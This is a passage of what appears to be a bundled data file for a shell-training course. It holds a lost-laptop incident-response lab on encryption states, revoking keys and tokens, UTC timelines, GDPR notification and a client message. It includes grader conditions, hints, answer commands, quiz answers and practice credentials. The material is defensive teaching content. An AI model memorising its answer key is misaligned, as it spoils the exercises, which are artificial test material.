/revoked|blocked|closed|disabled|removed/i) && has(/home/learner/case/to-museum.md, /07700\\s?900\\s?118/) && !has(/home/learner/case/to-museum.md, /Simon|Grant/)",see:{t:"Whom do you tell?",id:"s-whom-do-you-tell"},near:[{k:"if",cond:"has(/home/learner/case/to-museum.md, /Simon|Grant/)",html:"Leave the name of your colleague out. The firm is responsible."},{k:"if",cond:"exists(/home/learner/case/to-museum.md) && !has(/home/learner/case/to-museum.md, /not\\s+(been\\s+)?encrypted|unencrypted|without\\s+encryption/i)",html:"Say it openly: the card was not encrypted."},{k:"if",cond:"exists(/home/learner/case/to-museum.md) && !has(/home/learner/case/to-museum.md, /\\b(21|twenty-one)\\b/i)",html:"Of how many people was the data? They need the number."},{k:"if",cond:"exists(/home/learner/case/to-museum.md) && !has(/home/learner/case/to-museum.md, /07700\\s?900\\s?118/)",html:"Whom can they call? The number of Rachel is 07700 900 118."},{k:"if",cond:"exists(/home/learner/case/to-museum.md) && !has(/home/learner/case/to-museum.md, /revoked|blocked|closed|disabled|removed/i)",html:"What have you done already? One sentence, for example that the accesses are blocked."}],hints:["The file is <code>~/case/to-museum.md</code>. Five sentences are enough.","It needs the date, &quot;not encrypted&quot;, names, email, phone, the number 21, what is blocked, and 07700 900 118.","For example with <code>nano</code>: &quot;On 18 November 2026, one of our laptops was left on a train. In it was a memory card that was not encrypted, with your list of 21 members: names, email addresses and phone numbers. We have blocked all accesses of the laptop. Questions: Rachel Moore, 07700 900 118.&quot;"],learnHtml:"The reader wants to know: what, when, which data, what now, whom do I call? The lesson has an example for each part.",answer:{cmds:['echo "On 18 November 2026, one of our laptops was left on a train. In it was a memory card that was not encrypted, with your list of 21 members: names, email addresses and phone numbers. We have blocked all accesses of the laptop. Questions: Rachel Moore, 07700 900 118." > ~/case/to-museum.md']},titleHtml:"Rachel needs a text for the museum. Write <code>~/case/to-museum.md</code>: the date, what was lost, that the card was <strong>not encrypted</strong>, which data (names, email, phone) of how many people, what you have done, and whom they can call",detailHtml:"No excuses, no name of a colleague. The number of Rachel is 07700 900 118."},{id:"heron",title:"A new computer for Simon: `heron`. Copy his folders `engagements` and `setup` out of the backup into the home folder there, and **no** old key or token",detail:"You sign in as `learner`, password `shellschool`.",type:"simulated_state",condition:"hostLike(heron, /home/learner/engagements/2026-11-northpier/notes.md, /berth plan/) && hostLike(heron, /home/learner/setup/bootstrap.sh, /apt-get/) && !hostLike(heron, /home/learner/.ssh/id_ed25519, /PRIVATE/) && !hostLike(heron, /home/learner/.config/notes-sync/config.ini, /byp_/) && !hostLike(heron, /home/learner/bin/nightly.sh, /byp_/)",see:{t:"Which doors?",id:"s-which-doors"},near:[{k:"if",cond:"hostLike(heron, /home/learner/simon/.ssh/id_ed25519, /PRIVATE/)",html:"You have copied everything, also the old keys. Delete <code>simon</code> on <code>heron</code>, and copy only the two folders."},{k:"if",cond:"hostLike(heron, /home/learner/.ssh/id_ed25519, /PRIVATE/)",html:"An old key is on the new computer. It is revoked, and anybody may have a copy. Delete it there."},{k:"cmd",re:"^scp (?!.*-\\w*r)",fl:"",html:"These are folders. <code>scp</code> needs <code>-r</code> for that."},{k:"cmd",re:"^scp .*(?<!:|:\\S+)$",fl:"",html:"Without a colon at the end, <code>scp</code> makes a file on your own computer. Write <code>learner@heron:</code>."}],hints:["The folders lie in <code>curlew/home/simon/</code>. <code>scp -r</code> takes several of them at once.","The password on <code>heron</code> is shellschool, and you sign in as learner.","<code>scp -r curlew/home/simon/engagements curlew/home/simon/setup learner@heron:</code>"],learnHtml:"Simon needs his work, and not his old keys. Those are burnt. On the new computer he makes fresh ones himself.",answer:{cmds:["scp -r curlew/home/simon/engagements curlew/home/simon/setup learner@heron:"]},titleHtml:"A new computer for Simon: <code>heron</code>. Copy his folders <code>engagements</code> and <code>setup</code> out of the backup into the home folder there, and <strong>no</strong> old key or token",detailHtml:"You sign in as <code>learner</code>, password <code>shellschool</code>."},{id:"line",title:"Write `~/case/timeline.md`, everything in UTC and in the right order: laptop asleep, Simon gets off, laptop online again, Simon calls",detail:"One line for each, beginning with the time, like `07:52 ...`.",type:"simulated_state",condition:"has(/home/learner/case/timeline.md, /07:52[\\s\\S]*\\n[^\\n]*08:12[\\s\\S]*\\n[^\\n]*08:31[\\s\\S]*\\n[^\\n]*08:50/) && !has(/home/learner/case/timeline.md, /09:31/) && has(/home/learner/case/timeline.md, /UTC/)",see:{t:"Times",id:"s-times"},near:[{k:"if",cond:"has(/home/learner/case/timeline.md, /09:31/)",html:"09:31 is the time of the ticket server. In UTC it is 08:31."},{k:"if",cond:"has(/home/learner/case/timeline.md, /07:52/) && !has(/home/learner/case/timeline.md, /UTC/)",html:"Which clock is it? Write UTC at the top."},{k:"if",cond:"has(/home/learner/case/timeline.md, /08:50[\\s\\S]*08:31/)",html:"The order: 08:31 comes before 08:50."}],hints:["The times: 07:52 from <code>devices.log</code>, 08:12 and 08:50 from <code>calls.txt</code>, 08:31 from <code>tickets.log</code>, already in UTC.","The first line says &quot;All times in UTC&quot;. Then one line for each event.","With <code>nano ~/case/timeline.md</code>: &quot;07:52 laptop asleep&quot;, &quot;08:12 left on the train&quot;, &quot;08:31 online again from 203.0.113.140&quot;, &quot;08:50 Simon calls&quot;."],learnHtml:"Now everything on one clock. Whoever reads this in a year must understand it without you.",answer:{cmds:["printf 'All times in UTC, 2026-11-18\\n07:52 laptop goes to sleep (devices.log)\\n08:12 Simon gets off without it (his call)\\n08:31 laptop online again from 203.0.113.140 (tickets.log)\\n08:50 Simon calls (calls.txt)\\n' > ~/case/timeline.md"]},titleHtml:"Write <code>~/case/timeline.md</code>, everything in UTC and in the right order: laptop asleep, Simon gets off, laptop online again, Simon calls",detailHtml:"One line for each, beginning with the time, like <code>07:52 ...</code>."},{id:"rep",title:"Write the report",type:"simulated_state",condition:"report.ok",see:{t:"Afterwards",id:"s-afterwards"},near:[],hints:["Open the app <strong>Report</strong>. Everything in it you have found already.","The laptop was asleep, and encryption protects fully only when it is off. One key, one VPN access and two tokens make four doors.","Asleep; probably, but not certainly; the memory card; 21; 203.0.113.140; 4; no client data on cards without encryption, and laptops that shut down."],learnHtml:"Facts first, then the one lesson that prevents the next case. &quot;Be more careful&quot; is not a lesson, because nobody can check it.",answer:{steps:["Asleep; probably, but not certainly; the memory card; 21; 203.0.113.140; 4; no client data on cards without encryption, and laptops that shut down."]},titleHtml:"Write the report"}],flags:[],quiz:[{id:"q1",prompt:"Two laptops with encrypted disks are lost. One was shut down, the other one was asleep. What is the difference?",options:["The sleeping one decrypts its whole disk as soon as the battery is empty","None, the disk is encrypted in both","In the sleeping one, the key of the disk is still in the memory"],correct:2,explanation:"Whoever gets at the memory, or past the lock screen, gets at the data. So shut it down before a journey, or use hibernation with an encrypted disk.",promptHtml:"Two laptops with encrypted disks are lost. One was shut down, the other one was asleep. What is the difference?",optionsHtml:["The sleeping one decrypts its whole disk as soon as the battery is empty","None, the disk is encrypted in both","In the sleeping one, the key of the disk is still in the memory"],explHtml:"Whoever gets at the memory, or past the lock screen, gets at the data. So shut it down before a journey, or use hibernation with an encrypted disk."},{id:"q2",prompt:"Why did you look into the backup before you closed the last door?",options:["It shows which keys and tokens were on the laptop","To make sure that Simon has told the truth about his files","Because a backup must be tested every day"],correct:0,explanation:"Nobody knows by heart what lies on his disk. The backup is the best list that you can get. Doors that you know already are closed at once, of course.",promptHtml:"Why did you look into the backup before you closed the last door?",optionsHtml:["It shows which keys and tokens were on the laptop","To make sure that Simon has told the truth about his files","Because a backup must be tested every day"],explHtml:"Nobody knows by heart what lies on his disk. The backup is the best list that you can get. Doors that you know already are closed at once, of course."},{id:"q3",prompt:"Who has to tell the data protection authority about the list of members, under the GDPR?",options:["Nobody, because the laptop came back","The museum, whose data it is","Simon, in person","The railway, because it happened on a train"],correct:1,explanation:"The museum decides what happens with the data, so it is the controller. Saltmarsh works on its behalf and must tell the museum without undue delay.",promptHtml:"Who has to tell the data protection authority about the list of members, under the GDPR?",optionsHtml:["Nobody, because the laptop came back","The museum, whose data it is","Simon, in person","The railway, because it happened on a train"],explHtml:"The museum decides what happens with the data, so it is the controller. Saltmarsh works on its behalf and must tell the museum without undue delay."},{id:"q4",prompt:"The laptop is back, and looks untouched. What now?",options:["Go on using it, nothing is missing","Erase it and set it up again. The keys stay revoked","Turn the old keys on again, because they were not used"],correct:1,explanation:"It was in strange hands, and it was online. Nobody can prove that nothing was changed, and a new set-up takes an hour.",promptHtml:"The laptop is back, and looks untouched. What now?",optionsHtml:["Go on using it, nothing is missing","Erase it and set it up again. The keys stay revoked","Turn the old keys on again, because they were not used"],explHtml:"It was in strange hands, and it was online. Nobody can prove that nothing was changed, and a new set-up takes an hour."},{id:"q5",prompt:"Why does the message to the museum not name the colleague?",options:["The firm is responsible, and a name does not help the museum","Because he has asked for it","It is forbidden by law to name employees"],correct:0,explanation:"Whoever gets blamed in public will hide the next mistake for longer. In the report, the cause matters, not the person.",promptHtml:"Why does the message to the museum not name the colleague?",optionsHtml:["The firm is responsible, and a name does not help the museum","Because he has asked for it","It is forbidden by law to name employees"],explHtml:"Whoever gets blamed in public will hide the next mistake for longer. In the report, the cause matters, not the person."}],groups:[{title:"What do we know?",checks:["state","card","hour"]},{title:"Close the doors",checks:["restore","ssh","vpn","tok"]},{title:"What has happened?",checks:["used","people"]},{title:"Tell them",checks:["law","msg"]},{title:"Go on",checks:["heron","line","rep"]}],walk:`<ol>
<li><code>calls.txt</code>, then <code>grep curlew devices.log | tail -1</code>.</li>
<li><code>jq &#39;.volumes[] | select(.encrypted == false)&#39; curlew.json</code>.</li>
<li>Case Desk: doors first.</li>
<li><code>restic ... restore latest --target ~/case/curlew</code>.</li>
<li><code>ssh tester@jump01</code>: compare the middle part of the key.</li>
<li><code>wg pubkey</code>, then remove one <code>[Peer]</code> with three lines.</li>
<li><code>gitleaks dir curlew -v</code>: two tokens.</li>
<li><code>tickets.log</code>: subtract one hour.</li>
<li><code>sort -u</code> on the list of members.</li>
<li><code>date -u -d &#39;2026-11-18 09:30 UTC +72 hours&#39;</code>.</li>
<li><code>to-museum.md</code>.</li>
<li><code>scp -r</code> with two folders, not with the whole home folder.</li>
<li><code>timeline.md</code>.</li>
<li>Report.</li>
</ol>
`,lessonHtml:`<p>It happens to the best. A bag stays in the rack, a jacket on a chair, and with it goes a computer that opens half of your firm. This case needs everything from this module: encrypted disks, keys and tokens, the backup, evidence with exact times, and a computer that can be built again.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What a finder can really read, and what only perhaps</li>
<li>How to find all doors that a computer opens, and close only these</li>
<li>Who must be told, and in which time</li>
<li>How to write it down so that it helps the next time</li>
</ul>
<h2 id="s-what-can-a-finder-read">What can a finder read?</h2>
<p>&quot;The disk is encrypted&quot; is the beginning of the answer. The state of the computer is the rest:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>State</th>
<th>Where is the key of the disk?</th>
<th>Who can read the data?</th>
</tr>
</thead>
<tbody><tr>
<td>shut down</td>
<td>nowhere, it must be typed in</td>
<td>nobody without the passphrase</td>
</tr>
<tr>
<td>hibernated</td>
<td>with the memory on the disk, encrypted together with it</td>
<td>nobody, if this area is encrypted as well</td>
</tr>
<tr>
<td><strong>asleep</strong> (lid closed)</td>
<td>in the memory, which still has power</td>
<td>somebody with special knowledge, or with a hole in the lock screen</td>
</tr>
<tr>
<td>running, screen locked</td>
<td>in the memory</td>
<td>the same, and programs go on working in the background</td>
</tr>
<tr>
<td>running and open</td>
<td>in the memory</td>
<td>everybody</td>
</tr>
</tbody></table></div>
<p>A sleeping laptop wakes up when somebody opens the lid. The screen is locked, but the network is not: it joins a known wifi, synchronises notes, and shows its address in your logs. That can be a help for the investigation, and it also means that its tokens are in use.</p>
<p>And never forget the small things: <strong>memory cards, USB sticks, and discs</strong> in the slot. They are often not encrypted, and everybody can read them in any other computer. The partition that starts the computer is not encrypted either, but it holds only programs for starting.</p>
<h2 id="s-the-first-hour">The first hour</h2>
<ol>
<li><strong>Listen, and write down the times.</strong> No blame. Whoever is afraid tells you only half.</li>
<li><strong>Tell your lead</strong>, also when you do not know everything yet.</li>
<li><strong>Close the doors</strong>: VPN, SSH keys, tokens, sessions in the browser, passwords.</li>
<li><strong>Give the order to lock and erase</strong> the device. It waits until the device is online.</li>
<li><strong>Find out what was on it</strong>, and tell those whose data it was.</li>
</ol>
<p>Then come the lost property office, the new computer and the report.</p>
<h2 id="s-which-doors">Which doors?</h2>
<p>Nobody knows by heart what lies on his disk. The best list is the <strong>backup</strong>: it is a copy of the lost computer from last night.</p>
<pre><code class="language-bash">export RESTIC_PASSWORD_COMMAND=&quot;pass show team/curlew&quot;
restic -r /mnt/vault/curlew snapshots
restic -r /mnt/vault/curlew restore latest --target ~/case/curlew
find ~/case/curlew -type f
</code></pre>
<p>Then search in it, as in lab 10:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Door</th>
<th>Where it lies</th>
<th>How to recognise it on the other side</th>
</tr>
</thead>
<tbody><tr>
<td>SSH</td>
<td><code>~/.ssh/*.pub</code></td>
<td>the long middle part of the public key in <code>authorized_keys</code>. The name at the end is only a comment, and anybody can change it</td>
</tr>
<tr>
<td>WireGuard</td>
<td><code>/etc/wireguard/*.conf</code></td>
<td>the public key, which you calculate from the private one with <code>wg pubkey</code></td>
</tr>
<tr>
<td>Tokens</td>
<td>settings and scripts, found with <code>gitleaks dir</code> (see lab 8 for older versions)</td>
<td>the first characters, which the server shows in its list</td>
</tr>
<tr>
<td>Websites</td>
<td>the profile of the browser</td>
<td>end all sessions of the account</td>
</tr>
</tbody></table></div>
<pre><code class="language-bash">grep PrivateKey FILE | cut -d&#39; &#39; -f3 | wg pubkey
</code></pre>
<p>Close <strong>exactly</strong> these. If you remove all keys of all people, the whole firm stands still, and the next time nobody will call you so quickly.</p>
<p>The restored files are now a second copy of all these secrets, and of the data of the client. When the case is over, delete the folder.</p>
<h2 id="s-times">Times</h2>
<p>Three logs, three clocks. <code>+01:00</code> at the end means that this clock is one hour ahead of UTC: 09:31+01:00 is 08:31 UTC. Let the computer calculate:</p>
<pre><code class="language-bash">date -u -d &#39;2026-11-18T09:31:08+01:00&#39; +%H:%M
</code></pre>
<p>Write the timeline in UTC only, and say so at the top. One line for each event: time, what happened, and from where you know it.</p>
<h2 id="s-whom-do-you-tell">Whom do you tell?</h2>
<p>If data about people is concerned, there is a law. In the European Union it is the <strong>GDPR</strong>, and the United Kingdom has nearly the same rules:</p>
<ul>
<li>The <strong>controller</strong> decides why and how the data is used. Here that is the museum. It must tell the authority <strong>within 72 hours</strong> after it has learned about it, unless there is unlikely to be a risk for the people.</li>
<li>The <strong>processor</strong> works for the controller. Here that is Saltmarsh. It must tell the controller <strong>without undue delay</strong>.</li>
<li>If the risk for the people is high, they must be told as well.</li>
</ul>
<p>And do not forget the clients whose data was on the <strong>encrypted</strong> disk. The laptop was asleep, so &quot;probably safe&quot; is all that you can say. Most contracts want to be told in this case as well, and a new password for the test accounts costs nobody much.</p>
<p>The hours at night and at the weekend count too. A first message may have holes: what is missing can follow. Other countries and contracts have other rules, so in real life a lawyer or the data protection officer looks at it. Module 31 has more about it.</p>
<p>A good message to a client is short:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td>what and when</td>
<td>&quot;On 18 November 2026 at about 08:12 UTC, one of our laptops was left on a train.&quot;</td>
</tr>
<tr>
<td>what it means for them</td>
<td>&quot;In it was a memory card that was not encrypted, with your list of 21 members: names, email addresses and phone numbers.&quot;</td>
</tr>
<tr>
<td>what you have done</td>
<td>&quot;We have blocked all accesses of the laptop.&quot;</td>
</tr>
<tr>
<td>what comes next</td>
<td>&quot;We will write again today at 17:00.&quot;</td>
</tr>
<tr>
<td>who answers</td>
<td>&quot;Rachel Moore, 07700 900 118&quot;</td>
</tr>
</tbody></table></div>
<p>No &quot;we take security very seriously&quot;, no excuses, and no name of the colleague.</p>
<h2 id="s-afterwards">Afterwards</h2>
<p>If the laptop comes back, erase it and set it up again. It was in strange hands. Its old keys stay revoked for ever.</p>
<p>And then the question that counts: what would have made this harmless? Not &quot;be more careful&quot;, because that never holds. Better: laptops that shut down when the lid is closed for long, cards that are encrypted or forbidden, tokens with few rights and a short life, and a list of who has which key.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://eur-lex.europa.eu/eli/reg/2016/679/oj" target="_blank" rel="noopener noreferrer">GDPR, Articles 33 and 34</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/61/r3/final" target="_blank" rel="noopener noreferrer">NIST SP 800-61 Rev. 3, Incident Response</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/111/final" target="_blank" rel="noopener noreferrer">NIST SP 800-111, Storage Encryption for End User Devices</a></li>
</ul>
`,module:"32-toolkit"}]};export{o as default};
